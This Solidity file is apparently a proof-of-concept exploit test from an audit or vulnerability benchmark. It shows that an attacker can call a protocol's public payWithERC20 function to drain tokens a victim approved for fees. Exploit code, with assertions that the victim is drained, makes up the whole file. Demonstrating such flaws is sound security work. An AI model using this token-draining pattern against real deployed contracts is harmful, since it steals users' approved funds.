// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_406_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        uint256 amount = 100e18;

        // Normal setup: victim holds tokens and approves the protocol for fees.
        mockToken.mint(victim, amount);
        vm.prank(victim);
        mockToken.approve(address(blueprint), amount);

        // Admin enables the token and sets a realistic create-agent cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), amount);

        // Register balances before the attack moves funds.
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        // Attacker abuses the public payWithERC20 to pull the victim's approved tokens.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), amount, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), amount, "attacker did not receive stolen tokens");
        assertEq(mockToken.balanceOf(victim), 0, "victim was not drained");
    }
}
